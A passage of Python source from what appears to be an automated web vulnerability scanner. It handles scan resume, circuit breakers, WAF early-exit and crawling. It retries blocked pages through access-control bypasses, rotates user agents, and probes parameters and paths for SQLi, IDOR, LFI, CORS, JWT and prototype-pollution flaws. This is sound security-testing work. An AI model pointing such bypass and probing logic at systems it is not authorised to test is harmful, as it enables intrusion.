    def _should_abort_scan(self):
        """Check combinato: timeout, WAF abort, error threshold."""
        if self._check_scan_timeout():
            return True
        if self._consecutive_blocks >= self._BLOCK_ABORT_THRESHOLD:
            return True
        if self._global_error_count >= self._GLOBAL_ERROR_ABORT_THRESHOLD:
            return True
        return False

    # ------------------------------------------------------------------ #
    # Scan session resume — issue #125                                    #
    # ------------------------------------------------------------------ #

    def _resume_scan_config(self):
        """Snapshot of config fields that participate in scan-identity hashing."""
        return {
            "target": self.target_url,
            "enabled_vuln_types": (
                sorted(self.enabled_vuln_types) if self.enabled_vuln_types else None
            ),
            "max_pages": self.max_pages,
            "depth": self.max_depth,
            "path_scope": bool(getattr(self, "path_scope", False)),
            "wordlist_base": getattr(self, "wordlist_base", None),
            "skip_discovery": bool(getattr(self, "skip_discovery", False)),
            "rps": getattr(self.rate_limiter, "requests_per_second", None),
        }

    def _drain_queue_to_list(self):
        """Pop every (url, depth) from ``self.url_queue`` into a plain list.

        The queue gets re-seeded from this list afterwards; we drain-then-refill
        instead of iterating the private storage so we never depend on
        ``queue.Queue`` internals.
        """
        items = []
        while True:
            try:
                items.append(self.url_queue.get_nowait())
            except Exception:
                break
        # Re-seed so the caller can keep processing.
        for item in items:
            try:
                self.url_queue.put_nowait(item)
            except Exception:
                break
        return items

    def _save_resume_state(self, *, force=False):
        """Persist scanner state if ``resume_output_path`` is configured.

        ``force=True`` bypasses the ``resume_save_every`` throttle (used on
        scan end / abort to guarantee the final state hits disk).
        """
        if not self.resume_output_path:
            return
        pages = len(self.visited_urls)
        if not force and (pages - self._resume_last_save_at) < self.resume_save_every:
            return
        try:
            from core.session.resume import ScanIdentity, build_state, SessionStore
            from core import __version__ as _ver
        except ImportError:
            from session.resume import ScanIdentity, build_state, SessionStore  # type: ignore
            from __init__ import __version__ as _ver  # type: ignore
        config = self._resume_scan_config()
        scan_id = ScanIdentity.compute(self.target_url, config)
        state = build_state(
            scan_id=scan_id,
            target=self.target_url,
            version=_ver,
            config=config,
            visited_urls=self.visited_urls,
            queue_items=self._drain_queue_to_list(),
            results=self.results,
            pages_processed=pages,
            total_findings=len(self.results.get("vulnerabilities", [])),
            started_at=getattr(self, "_resume_started_at", None),
            recon_stack=getattr(self, "_resume_recon_stack", None) or None,
            recon_bypasses=getattr(self, "_resume_recon_bypasses", None) or None,
        )
        try:
            SessionStore.save(state, self.resume_output_path)
            self._resume_last_save_at = pages
            logger.debug(
                "resume: saved state (%d visited, ~%d queued) → %s",
                pages, self.url_queue.qsize(), self.resume_output_path,
            )
        except OSError as e:
            logger.warning("resume: failed to save state (%s)", e)

    def _load_resume_state(self):
        """Hydrate crawler state from ``resume_input_path``.

        Returns the loaded :class:`SessionState` or ``None`` if nothing was
        loaded. Mismatched scan_id raises ``ValueError`` (surfaced to the user
        so they don't silently resume the wrong scan).
        """
        if not self.resume_input_path:
            return None
        try:
            from core.session.resume import ScanIdentity, SessionStore
        except ImportError:
            from session.resume import ScanIdentity, SessionStore  # type: ignore
        state = SessionStore.load(self.resume_input_path)
        expected = ScanIdentity.compute(self.target_url, self._resume_scan_config())
        if state.scan_id != expected:
            raise ValueError(
                f"resume: scan identity mismatch — session file was for a "
                f"different scan configuration (file={state.scan_id[:12]}..., "
                f"current={expected[:12]}...). Refusing to merge."
            )
        # Hydrate.
        self.visited_urls = set(state.visited_urls)
        # Drain the current queue (likely empty at this point) then re-seed.
        self._drain_queue_to_list()
        while True:
            try:
                self.url_queue.get_nowait()
            except Exception:
                break
        for item in state.queue:
            if isinstance(item, (list, tuple)) and len(item) == 2:
                try:
                    self.url_queue.put_nowait((item[0], int(item[1])))
                except Exception:
                    break
        # Restore prior results (findings + endpoints + stats).
        if isinstance(state.results, dict) and state.results:
            # Merge: keep whatever the current init populated, overlay saved.
            self.results.update(state.results)
        self._resume_started_at = state.started_at or None
        logger.info(
            "resume: loaded state — %d visited, %d queued, %d findings carried over",
            len(self.visited_urls), self.url_queue.qsize(),
            len(self.results.get("vulnerabilities", [])),
        )
        return state

    # ------------------------------------------------------------------ #
    # Circuit breaker per (base_url, param_name) — issue #91               #
    # ------------------------------------------------------------------ #

    def _circuit_key(self, base_url: str, param_name: str):
        """Hashable key for the circuit-breaker state."""
        return (str(base_url), str(param_name) if param_name is not None else '')

    def _is_circuit_broken(self, base_url: str, param_name: str = '') -> bool:
        """True if (base_url, param_name) is currently circuit-broken.

        Half-open: after ``_CIRCUIT_HALF_OPEN_SEC`` seconds from the trip, the
        key is removed so the next attempt goes through — a transient WAF
        spike or isolated timeout no longer murders the rest of the scan.
        Silent skips are counted in ``_circuit_skipped_counts`` so the caller
        can report honestly instead of printing \"Tested N payloads\" for 0
        actual requests.
        """
        # Robust against partial stubs used in tests: use getattr with safe
        # defaults so a __new__'d SmartCrawler without the full __init__ run
        # still gets a sensible answer.
        skipped = self.__dict__.setdefault('_circuit_skipped_counts', {})
        # Back-compat: some unit tests set the legacy ``_url_circuit_broken``
        # (a URL-wide set) directly on a stub crawler. Honour it so those
        # existing test fixtures keep working without change.
        legacy = getattr(self, '_url_circuit_broken', None)
        if legacy and base_url in legacy:
            key_bc = self._circuit_key(base_url, param_name)
            skipped[key_bc] = skipped.get(key_bc, 0) + 1
            return True
        broken = getattr(self, '_circuit_broken', None)
        if not broken:
            return False
        key = self._circuit_key(base_url, param_name)
        fired_at = broken.get(key)
        if fired_at is None:
            return False
        half_open = getattr(self, '_CIRCUIT_HALF_OPEN_SEC', 120)
        if time.time() - fired_at >= half_open:
            # Half-open: give it another try.
            broken.pop(key, None)
            self.__dict__.setdefault('_circuit_error_counts', {})[key] = 0
            return False
        skipped[key] = skipped.get(key, 0) + 1
        return True

    def _record_circuit_error(self, base_url: str, param_name: str = '') -> bool:
        """Increment the error counter for (base_url, param_name) and trip the
        breaker when the threshold is reached. Returns True if just tripped."""
        key = self._circuit_key(base_url, param_name)
        self._circuit_error_counts[key] = self._circuit_error_counts.get(key, 0) + 1
        if self._circuit_error_counts[key] >= self._CIRCUIT_BREAKER_THRESHOLD \
                and key not in self._circuit_broken:
            self._circuit_broken[key] = time.time()
            logger.warning(
                f"Circuit breaker: tripped for {base_url} param={param_name!r} "
                f"after {self._circuit_error_counts[key]} consecutive errors "
                f"(half-open in {self._CIRCUIT_HALF_OPEN_SEC}s)"
            )
            return True
        return False

    def _reset_circuit(self, base_url: str, param_name: str = ''):
        """Reset on a successful request — closes the breaker if open."""
        key = self._circuit_key(base_url, param_name)
        if key in self._circuit_error_counts:
            self._circuit_error_counts[key] = 0
        self._circuit_broken.pop(key, None)

    def _circuit_skipped_total(self, base_url: str, param_name: str = '') -> int:
        """How many payloads have been silently skipped for this (url, param)
        — used by the caller to print 'Skipped N' instead of 'Tested N'."""
        return self._circuit_skipped_counts.get(
            self._circuit_key(base_url, param_name), 0)

    # ------------------------------------------------------------------ #
    # Per-param WAF early-exit — issue #74                                 #
    # ------------------------------------------------------------------ #

    def _record_waf_block(self, base_url: str, param_name: str):
        """Increment the consecutive-WAF-block counter for (base_url, param).
        When ``_WAF_PARAM_EARLY_EXIT`` is reached, mark the parameter as
        blocked_unconfirmed so the outer loop can early-exit."""
        key = self._circuit_key(base_url, param_name)
        self._waf_block_counts[key] = self._waf_block_counts.get(key, 0) + 1
        if self._waf_block_counts[key] >= self._WAF_PARAM_EARLY_EXIT \
                and key not in self._waf_blocked_params:
            self._waf_blocked_params.add(key)
            logger.warning(
                f"WAF early-exit: {base_url} param={param_name!r} after "
                f"{self._waf_block_counts[key]} consecutive WAF blocks "
                f"(marking blocked_unconfirmed)"
            )

    def _reset_waf_block(self, base_url: str, param_name: str):
        """Reset on any non-WAF response: a single 200/4xx-non-WAF proves the
        WAF isn't locking this parameter down, so don't trigger early-exit on
        the next isolated 403 later in the payload list."""
        key = self._circuit_key(base_url, param_name)
        if self._waf_block_counts.get(key, 0) > 0:
            self._waf_block_counts[key] = 0

    def _is_param_waf_blocked(self, base_url: str, param_name: str) -> bool:
        """True once ``_WAF_PARAM_EARLY_EXIT`` consecutive WAF blocks have
        been seen on this parameter — safe to stop paying for more payloads."""
        return self._circuit_key(base_url, param_name) in self._waf_blocked_params

    def crawl_page(self, url, depth=0):
        """Crawl a single page and extract information with extended analysis"""
        if depth > self.max_depth or len(self.visited_urls) >= self.max_pages:
            return
        
        normalized_url = self.normalize_url(url)
        if normalized_url in self.visited_urls:
            return
        
        self.visited_urls.add(normalized_url)
        logger.info(f"Crawling: {url} (depth: {depth})")
        if self.verbose:
            print(f"\n🕷️ Crawling page: {url} (depth: {depth}, visited: {len(self.visited_urls)})")
        
        try:
            # Throttle and rotate user agent before each request
            self.rate_limiter.wait()
            self._rotate_user_agent()

            # Make request with dynamic timeout based on depth
            timeout = 15 if depth == 0 else 10
            # Always follow redirects - at depth > 0, not following redirects
            # causes empty response bodies when DVWA/apps redirect (session, HTTP→HTTPS)
            allow_redirects = True

            # Try normal request first
            response = self.session.get(url, timeout=timeout, verify=False, allow_redirects=allow_redirects)

            # GraphQL opportunistic probe: when the URL path looks like a
            # GraphQL endpoint (/graphql, /graphiql, /api/graphql, /query),
            # or the server returns JSON that hints at GraphQL
            # ("__typename" / "errors" shape), run the misconfiguration probe
            # once. Dedup is handled inside _graphql_context_scan_once.
            if GRAPHQL_CONTEXT_AVAILABLE:
                self._graphql_context_scan_once(url, response)

            # Server-Side Prototype Pollution probe: fire on endpoints that
            # look like Node.js JSON APIs (tech hint or content-type). The
            # detector sends a pollution attempt and a clean follow-up; a
            # random marker in the follow-up body proves pollution. Dedup
            # is handled inside _sspp_context_scan_once. Honours the shared
            # --prototype-pollution / -X prototype_pollution selection flags.
            if (PP_CONTEXT_AVAILABLE and response is not None
                    and self._vuln_type_enabled('prototype_pollution')):
                self._sspp_context_scan_once(url, response)

            # CORS misconfiguration probe: send 5 crafted Origin headers and
            # one OPTIONS preflight, read ACAO/ACAC response headers only.
            # Dedup is handled inside _cors_context_scan_once. Honours the
            # shared --cors / -X cors selection flags.
            if CORS_CONTEXT_AVAILABLE and self._vuln_type_enabled('cors'):
                self._cors_context_scan_once(url)

            # JWT scanner-wide probe. Fires once when the session carries a
            # Bearer JWT AND the current page is a viable sentinel (200 with
            # the token, non-200 without it). Dedup inside the helper.
            if JWT_CONTEXT_AVAILABLE and response is not None and response.status_code == 200:
                self._jwt_context_scan_once(url)

            # If blocked (403/401) and we have bypasses, try them
            if response.status_code in [401, 403] and self.bypass_manager and self.bypass_manager.validated_bypasses:
                if self.verbose:
                    print(f"🚫 Access denied ({response.status_code}), trying bypasses...")
                
                for bypass in self.bypass_manager.validated_bypasses:
                    if self.verbose:
                        print(f"  🔧 Trying {bypass['type']}...")
                    
                    bypass_params = self.bypass_manager.apply_bypass_to_request(url, bypass)
                    if bypass_params:
                        try:
                            bypass_response = self.session.get(
                                bypass_params['url'],
                                headers=bypass_params.get('headers'),
                                timeout=timeout,
                                verify=False,
                                allow_redirects=allow_redirects
                            )
                            
                            if bypass_response.status_code not in [401, 403]:
                                if self.verbose:
                                    print(f"    ✅ Bypass successful! Status: {bypass_response.status_code}")
                                response = bypass_response
                                break
                            elif self.verbose:
                                print(f"    ❌ Still blocked: {bypass_response.status_code}")
                        except:
                            continue
            
            # Issue #80: catch-all redirect-into-block detection. Count
            # distinct source URLs that end up on the SAME blocking URL
            # via redirect. K distinct sources → same blocking URL → the
            # target has one decoy that catches everything; abort in a
            # handful of requests instead of grinding to 80 blocks.
            if (response.status_code in (401, 403)
                    and response.history
                    and response.url != url):
                sources = self._redirect_decoy_sources.setdefault(
                    response.url, set())
                sources.add(url)
                if (len(sources) >= self._CATCHALL_DECOY_THRESHOLD
                        and not self._catchall_decoy_tripped):
                    self._catchall_decoy_tripped = True
                    logger.error(
                        f"Catch-all decoy detected: {len(sources)} distinct "
                        f"URLs all redirect to {response.url} ({response.status_code}). "
                        f"Aborting early."
                    )
                    if self.verbose:
                        print(f"\n🪤 Catch-all decoy: {len(sources)} distinct "
                              f"paths → {response.url} ({response.status_code}). "
                              f"Aborting (no need to burn more requests).")
                    # Trip the generic abort path so the scan stops cleanly.
                    self._consecutive_blocks = self._BLOCK_ABORT_THRESHOLD
                    return

            # WAF/block tracking globale
            if not self._track_response_status(response.status_code):
                return  # abort: target sta bloccando

            response.raise_for_status()

            # Skip non-parseable responses (CSS, images, fonts served without extension)
            # NOTE: application/javascript IS allowed - JS files are analyzed for API endpoints and vulns
            content_type = response.headers.get('Content-Type', '').lower()
            skip_content_types = ['text/css', 'image/', 'font/', 'audio/', 'video/',
                                  'application/octet-stream', 'application/zip',
                                  'application/pdf',
                                  # RSS/Atom feeds: no forms, no DOM, no injection
                                  # sinks that an HTML-crawler probes. Parsing
                                  # them as HTML just emits XMLParsedAsHTMLWarning.
                                  'application/rss+xml', 'application/atom+xml',
                                  'application/rdf+xml']
            if content_type and any(ct in content_type for ct in skip_content_types):
                if self.verbose:
                    print(f"  ⏭️ Skipping non-parseable response: {content_type}")
                return

            # Detect technologies
            if not self.results['technologies']:
                self.results['technologies'] = self.tech_detector.detect(response, url)
            
            # Parse HTML
            soup = BeautifulSoup(response.text, 'html.parser')

            # Extract JavaScript content for analysis
            # ⚡ OTTIMIZZAZIONE: usa list + join invece di concatenazione ripetuta
            js_content_parts = []

            for script in soup.find_all('script'):
                src = script.get('src')
                if src:
                    js_url = urljoin(url, src)
                    self.results['javascript_files'].append(js_url)

                    # Only fetch same-host, in-scope scripts. A reflected payload
                    # can inject an external <script src> (e.g. the firing range's
                    # irrelevant.google.com); fetching it just burns DNS-retry
                    # time. is_valid_url() enforces host + --path-scope.
                    if not self.is_valid_url(js_url):
                        continue

                    # Analyze external JS
                    js_response = None
                    try:
                        # ⚡ Rate limiting
                        self.rate_limiter.wait()

                        js_response = self.session.get(js_url, timeout=5)

                        # Incrementa contatore HTTP requests
                        self.performance_monitor.increment_requests()

                        js_content_parts.append(js_response.text)
                        js_urls = self.extract_urls_from_js(js_response.text, url)
                        for js_url_found in js_urls:
                            if self.is_valid_url(js_url_found):
                                self._queue_url(js_url_found, depth + 1)
                                if '/api/' in js_url_found or '/v1/' in js_url_found:
                                    self.results['api_endpoints'].append(js_url_found)

                    except requests.Timeout:
                        logger.warning(f"Timeout fetching JS file: {js_url}")
                        self.performance_monitor.increment_errors()
                    except requests.ConnectionError:
                        logger.warning(f"Connection error fetching JS file: {js_url}")
                        self.performance_monitor.increment_errors()
                    except Exception as e:
                        logger.debug(f"Error fetching JS file {js_url}: {e}")
                        self.performance_monitor.increment_errors()
                    finally:
                        # ✅ CLEANUP: chiudi response
                        if js_response is not None:
                            try:
                                js_response.close()
                            except:
                                pass

                # Analyze inline JS
                if script.string:
                    js_content_parts.append(script.string)
                    js_urls = self.extract_urls_from_js(script.string, url)
                    for js_url_found in js_urls:
                        if self.is_valid_url(js_url_found):
                            self._queue_url(js_url_found, depth + 1)
                            if '/api/' in js_url_found or '/v1/' in js_url_found:
                                self.results['api_endpoints'].append(js_url_found)

            # ⚡ Crea js_content una volta sola (più efficiente di concatenazione ripetuta)
            js_content = "\n".join(js_content_parts)
            
            # Extract URLs for further crawling.
            # Issue #72: apply the malformed-href guard before queuing.
            # Valid absolute external URLs (http://…, https://…) and
            # well-formed relative paths both pass; only truly malformed
            # hrefs are dropped (embedded URL/quotes/angles). Without this,
            # junk like /api/"https://twitter.com/x" (broken template
            # output in generated HTML) generated 500s at scale.
            for tag in soup.find_all(['a', 'link']):
                href = tag.get('href')
                if not href:
                    continue
                if self._looks_like_malformed_href(href):
                    continue
                absolute_url = urljoin(url, href)
                if self.is_valid_url(absolute_url):
                    self._queue_url(absolute_url, depth + 1)
            
            # Extract comments
            comments = soup.find_all(string=lambda text: isinstance(text, str) and '<!--' in text)
            for comment in comments:
                if any(keyword in comment.lower() for keyword in ['todo', 'fixme', 'hack', 'bug', 'debug']):
                    self.results['comments'].append(comment.strip())
            
            # Extract emails
            emails = re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', response.text)
            self.results['emails'].extend(list(set(emails)))
            
            # EXTENDED PARAMETER ANALYSIS - IMMEDIATE TESTING
            parsed = urlparse(url)
            
            # 1. Traditional query parameters (?param=value)
            if parsed.query:
                self.analyze_url_parameters_immediately(url, response.text)
            
            # 2. Hash fragments (#!/route, #/user/123)
            if parsed.fragment:
                self.analyze_hash_fragments_immediately(url, parsed.fragment, response.text)
            
            # 3. Path segments (/product/123, /user/admin)
            self.analyze_path_segments_immediately(url, response.text)
            
            # 4. Dynamic JavaScript parameters (SPA routing, API calls)
            if js_content:
                self.analyze_dynamic_js_parameters_immediately(url, js_content, response.text)
            
            # 5. Enhanced form analysis (test inputs immediately)
            self.analyze_forms_immediately(soup, url, response.text)
            
        except requests.RequestException as e:
            self._track_global_error()
            logger.error(f"Error crawling {url}: {e}")
            if depth == 0 and 'timeout' in str(e).lower():
                try:
                    logger.info(f"Retrying {url} with longer timeout...")
                    response = self.session.get(url, timeout=30, verify=False)
                    self.crawl_page(url, depth)
                except:
                    pass
    
    def analyze_url_parameters_immediately(self, url, response_text):
        """Enhanced parameter analysis with behavioral fingerprinting"""
        parsed = urlparse(url)
        query_params = parse_query_params(parsed.query)

        if self.verbose:
            print(f"\n🔍 ANALYZING QUERY PARAMETERS: {url}")
        
        endpoint = {
            'url': url.split('?')[0],
            'method': 'GET',
            'parameters': [],
            'form': False,
            'source': 'query_parameters'
        }
        
        for param_name, param_value in query_params:
            param_data = {
                'name': param_name,
                'location': 'query',
                'type': 'string',
                'value_sample': param_value,
                'predicted_vulns': []
            }
            
            # BEHAVIORAL ANALYSIS FIRST
            if self.verbose:
                print(f"\n  🧪 BEHAVIORAL FINGERPRINTING: {param_name}")
            
            behavioral_results = self.behavioral_engine.fingerprint_endpoint(
                self.session,
                endpoint['url'],
                param_name,
                rate_limiter=self.rate_limiter,  # Passa rate limiter globale
                parallel=True,  # Abilita parallelizzazione
                max_workers=getattr(self, '_probe_workers', 5)
            )
            
            # Store behavioral results
            self.results['behavioral_analysis_results'].append({
                'endpoint': endpoint['url'],
                'parameter': param_name,
                'results': behavioral_results
            })
            
            # Get behavioral predictions
            behavioral_vulns = self.behavioral_engine.predict_vulnerabilities(behavioral_results)
            
            # Traditional analysis. query_params is a list of (name, value)
            # tuples (parse_query_params), so collect the names from it — the
            # old ``params.keys()`` referenced an undefined name and crashed
            # the crawl on every URL that carried a query string.
            all_param_names = [name for name, _ in query_params]
            traditional_vulns = self.param_analyzer.analyze_parameter(
                param_name, param_value, response_text
            )

            # Apply semantic context boost
            param_context = self.param_analyzer.analyze_parameter_context(param_name, all_param_names)
            if param_context['confidence_boost'] > 0:
                for vuln in traditional_vulns:
                    vuln['confidence'] = min(vuln['confidence'] + param_context['confidence_boost'], 95)
                    vuln['context'] += f" (semantic: {param_context['context']})"
                    vuln['evidence'] += f" | {param_context['reason']}"

            # Merge and prioritize vulnerabilities
            merged_vulns = self.merge_vulnerability_predictions(
                behavioral_vulns,
                traditional_vulns,
                behavioral_results
            )
            # Shape-based endpoint-level predictions (mass_assignment) that
            # the behavioural predictor does not emit — keeps verbose output
            # consistent and ensures the dispatch is reached on POST/PATCH/PUT
            # endpoints with params the predictor flagged for nothing else.
            merged_vulns = self._augment_with_endpoint_oneshots(merged_vulns, endpoint)

            if merged_vulns:
                if self.verbose:
                    print(f"  📍 Parameter '{param_name}' → predicted vulnerabilities:")
                    for vuln in merged_vulns:
                        confidence_level = self.get_confidence_level(vuln['confidence'])
                        print(f"    - {vuln['type'].upper()} ({confidence_level}): {vuln['evidence']}")
                        if 'behavioral_type' in vuln:
                            print(f"      🧬 Behavioral: {vuln['behavioral_type']}")

                for vuln in merged_vulns:
                    vuln['wordlists'] = self.wordlist_mapper.get_wordlists_for_vulnerability(
                        vuln['type'], self.results['technologies']
                    )
                    param_data['predicted_vulns'].append(vuln)

                # Test vulnerabilities immediately
                self.test_vulnerability_immediately(endpoint, param_data, merged_vulns)
            
            endpoint['parameters'].append(param_data)
        
        if endpoint['parameters']:
            self.endpoints.append(endpoint)
            if self.verbose:
                print(f"    ✅ Added endpoint with {len(endpoint['parameters'])} parameters")
    
    def merge_vulnerability_predictions(self, behavioral_vulns, traditional_vulns, behavioral_results):
        """Intelligently merge behavioral and traditional predictions"""
        merged = {}
        
        # Add behavioral predictions with boost
        for vuln in behavioral_vulns:
            key = vuln['type']
            merged[key] = vuln.copy()
            merged[key]['source'] = 'behavioral'
            merged[key]['behavioral_results'] = behavioral_results
        
        # Add or merge traditional predictions
        for vuln in traditional_vulns:
            key = vuln['type']
            if key in merged:
                # Boost confidence if both methods agree
                merged[key]['confidence'] = min(100, merged[key]['confidence'] + 15)
                merged[key]['evidence'] += f" + {vuln['evidence']}"
                merged[key]['source'] = 'both'
            else:
                merged[key] = vuln.copy()
                merged[key]['source'] = 'traditional'
        
        # Convert to list and sort by confidence
        result = list(merged.values())
        result.sort(key=lambda x: x['confidence'], reverse=True)
        
        return result
    
    def get_confidence_level(self, confidence):
        """Convert numeric confidence to human-readable level"""
        if confidence >= 90:
            return "CRITICAL confidence"
        elif confidence >= 75:
            return "HIGH confidence"
        elif confidence >= 50:
            return "MEDIUM confidence"
        elif confidence >= 25:
            return "LOW confidence"
        else:
            return "MINIMAL confidence"
    
    def analyze_hash_fragments_immediately(self, url, fragment, response_text):
        """Analyze hash fragments for SPA routing and injection points"""
        if self.verbose:
            print(f"\n📱 ANALYZING HASH FRAGMENT: {url}#{fragment}")
        
        # Common SPA routing patterns
        spa_patterns = [
            r'#!/([^/]+)(?:/([^/]+))*',  # Angular: #!/route/param
            r'#/([^/]+)(?:/([^/]+))*',   # React/Vue: #/route/param  
            r'#([^/]+)(?:/([^/]+))*'     # Generic hash routing
        ]
        
        extracted_params = []
        
        for pattern in spa_patterns:
            matches = re.findall(pattern, fragment)
            if matches:
                if isinstance(matches[0], tuple):
                    for match in matches:
                        for param in match:
                            if param and param not in extracted_params:
                                extracted_params.append(param)
                else:
                    for param in matches:
                        if param and param not in extracted_params:
                            extracted_params.append(param)
        
        # Also split by common separators
        fragment_parts = re.split(r'[#!/&=?]', fragment)
        for part in fragment_parts:
            if part and len(part) > 1 and part not in extracted_params:
                extracted_params.append(part)
        
        if not extracted_params:
            return
        
        if self.verbose:
            print(f"  📍 Extracted hash parameters: {extracted_params}")
        
        # Create endpoint for hash parameters
        endpoint = {
            'url': url,
            'method': 'GET',
            'parameters': [],
            'form': False,
            'source': 'hash_fragment'
        }
        
        for i, param_value in enumerate(extracted_params):
            param_name = f"hash_param_{i}"
            
            param_data = {
                'name': param_name,
                'location': 'hash',
                'type': 'string',
                'value_sample': param_value,
                'predicted_vulns': []
            }
            
            # Analyze the parameter value for vulnerability patterns
            vulns = self.param_analyzer.analyze_parameter(
                param_value, param_value, response_text
            )
            
            # Additional SPA-specific vulnerabilities
            if param_value.isdigit():
                vulns.append({
                    'type': 'idor',
                    'confidence': 60, 
                    'context': 'spa_id_param',
                    'evidence': f'ID-like parameter in SPA route: {param_value}'
                })
            
            # Check for route injection possibilities
            if any(keyword in param_value.lower() for keyword in ['admin', 'user', 'account', 'profile']):
                vulns.append({
                    'type': 'access_control',
                    'confidence': 35,
                    'context': 'spa_route_access',
                    'evidence': f'Sensitive route parameter: {param_value}'
                })

            # Shape-based mass_assignment prediction on state-changing endpoints.
            vulns = self._augment_with_endpoint_oneshots(vulns, endpoint)

            if vulns:
                if self.verbose:
                    print(f"    - '{param_value}' → predicted vulnerabilities:")
                    for vuln in vulns:
                        print(f"      * {vuln['type'].upper()} ({vuln['confidence']} confidence): {vuln['evidence']}")
                
                for vuln in vulns:
                    vuln['wordlists'] = self.wordlist_mapper.get_wordlists_for_vulnerability(
                        vuln['type'], self.results['technologies']
                    )
                    param_data['predicted_vulns'].append(vuln)
                
                # Test hash parameter vulnerabilities immediately
                self.test_vulnerability_immediately(endpoint, param_data, vulns)
            
            endpoint['parameters'].append(param_data)
        
        if endpoint['parameters']:
            self.endpoints.append(endpoint)
    
    def analyze_path_segments_immediately(self, url, response_text):
        """Analyze URL path segments for injection points with behavioral analysis"""
        parsed = urlparse(url)
        path_segments = [seg for seg in parsed.path.split('/') if seg]
        
        if len(path_segments) < 2:  # Need at least some path structure
            return
        
        if self.verbose:
            print(f"\n🛣️ ANALYZING PATH SEGMENTS: {'/'.join(path_segments)}")
        
        # Identify potentially injectable segments
        injectable_segments = []
        
        for i, segment in enumerate(path_segments):
            # Numeric segments (IDs)
            if segment.isdigit():
                injectable_segments.append({
                    'index': i,
                    'value': segment,
                    'type': 'numeric_id',
                    'name': f'path_id_{i}'
                })
            
            # Base64-like segments
            elif len(segment) > 10 and re.match(r'^[A-Za-z0-9+/=]+$', segment):
                injectable_segments.append({
                    'index': i, 
                    'value': segment,
                    'type': 'base64_like',
                    'name': f'path_b64_{i}'
                })
            
            # UUID-like segments
            elif re.match(r'^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$', segment, re.I):
                injectable_segments.append({
                    'index': i,
                    'value': segment, 
                    'type': 'uuid',
                    'name': f'path_uuid_{i}'
                })
            
            # Alphanumeric tokens (session tokens, API keys)
            elif len(segment) > 8 and re.match(r'^[A-Za-z0-9]+$', segment):
                injectable_segments.append({
                    'index': i,
                    'value': segment,
                    'type': 'token',
                    'name': f'path_token_{i}'
                })
            
            # Filenames with extensions
            elif '.' in segment and len(segment) > 3:
                injectable_segments.append({
                    'index': i,
                    'value': segment,
                    'type': 'filename',
                    'name': f'path_file_{i}'
                })
        
        # Filter out already tested path segments to avoid redundancy
        new_injectable_segments = []
        for seg in injectable_segments:
            seg_key = path_segment_template(path_segments, seg['index'])
            if seg_key not in self.tested_path_segments:
                new_injectable_segments.append(seg)
                self.tested_path_segments.add(seg_key)
        
        if not new_injectable_segments:
            return
        
        if self.verbose:
            print(f"  📍 Injectable path segments found: {len(new_injectable_segments)}")
            for seg in new_injectable_segments:
                print(f"    - {seg['name']}: {seg['value']} ({seg['type']})")
        
        # Create endpoint for path segments
        endpoint = {
            'url': url,
            'method': 'GET', 
            'parameters': [],
            'form': False,
            'source': 'path_segments'
        }
        
        for segment_info in new_injectable_segments:
            param_data = {
                'name': segment_info['name'],
                'location': 'path',
                'type': segment_info['type'],
                'value_sample': segment_info['value'],
                'path_index': segment_info['index'],
                'predicted_vulns': []
            }
            
            # BEHAVIORAL ANALYSIS per path segments
            if self.verbose:
                print(f"\n  🧪 BEHAVIORAL FINGERPRINTING: {segment_info['name']} (path segment)")
            
            behavioral_results = self.behavioral_engine.fingerprint_path_segment(
                self.session,
                self.target_url,
                segment_info['index'],
                segment_info['value'],
                path_segments
            )
            
            # Store behavioral results
            self.results['behavioral_analysis_results'].append({
                'endpoint': url,
                'parameter': segment_info['name'],
                'type': 'path_segment',
                'results': behavioral_results
            })
            
            # Get behavioral predictions
            behavioral_vulns = []
            
            # Check if it's a static file
            file_behavior = behavioral_results.get('file_operations', {})
            static_behavior = behavioral_results.get('static_serving', {})
            
            if file_behavior.get('type') == 'static_file':
                # Static files - NO path traversal vulnerabilities
                if segment_info['value'].endswith('.css'):
                    behavioral_vulns.append({
                        'type': 'css_injection',
                        'confidence': 20,  # Low because most CSS is static
                        'evidence': 'CSS file detected - potential for CSS injection if dynamically generated'
                    })
            elif file_behavior.get('type') == 'dynamic_file_handler':
                # Dynamic file handling - potential vulnerabilities
                behavioral_vulns.extend([
                    {
                        'type': 'lfi',
                        'confidence': 75,
                        'evidence': f'Dynamic file handler detected for: {segment_info["value"]}',
                        'behavioral_type': 'dynamic_file_processing'
                    },
                    {
                        'type': 'path_traversal',
                        'confidence': 70,
                        'evidence': 'Server processes file paths dynamically',
                        'behavioral_type': 'dynamic_path_handling'
                    }
                ])
            
            # Traditional analysis only for non-static resources
            traditional_vulns = []
            if not (file_behavior.get('type') == 'static_file' or static_behavior.get('type') == 'static_resource'):
                # Original vulnerability assignment logic, but only for dynamic resources
                if segment_info['type'] == 'numeric_id':
                    traditional_vulns.extend([
                        {
                            'type': 'sqli',
                            'confidence': 60,
                            'context': 'path_numeric_id',
                            'evidence': f'Numeric ID in path: {segment_info["value"]}'
                        },
                        {
                            'type': 'idor',
                            'confidence': 85,
                            'context': 'path_id_access',
                            'evidence': f'Direct object reference in path: {segment_info["value"]}'
                        }
                    ])
                
                elif segment_info['type'] in ['base64_like', 'uuid', 'token']:
                    traditional_vulns.extend([
                        {
                            'type': 'idor',
                            'confidence': 60,
                            'context': 'path_token_access',
                            'evidence': f'Token-like parameter in path: {segment_info["value"][:20]}...'
                        },
                        {
                            'type': 'auth_bypass',
                            'confidence': 35,
                            'context': 'path_session_token',
                            'evidence': f'Potential session token in path'
                        }
                    ])
            
            # Merge predictions
            merged_vulns = self.merge_vulnerability_predictions(
                behavioral_vulns,
                traditional_vulns,
                behavioral_results
            )
            merged_vulns = self._augment_with_endpoint_oneshots(merged_vulns, endpoint)

            if merged_vulns:
                if self.verbose:
                    print(f"    📊 {segment_info['name']} vulnerabilities (after behavioral analysis):")
                    for vuln in merged_vulns:
                        print(f"      * {vuln['type'].upper()} ({vuln['confidence']}): {vuln['evidence']}")
                
                for vuln in merged_vulns:
                    vuln['wordlists'] = self.wordlist_mapper.get_wordlists_for_vulnerability(
                        vuln['type'], self.results['technologies']
                    )
                    param_data['predicted_vulns'].append(vuln)
                
                # Test vulnerabilities immediately
                self.test_vulnerability_immediately(endpoint, param_data, merged_vulns)
            
            endpoint['parameters'].append(param_data)
        
        if endpoint['parameters']:
            self.endpoints.append(endpoint)
    
    def analyze_dynamic_js_parameters_immediately(self, url, js_content, response_text):
        """Analyze JavaScript for dynamic parameters and API calls"""
        if self.verbose:
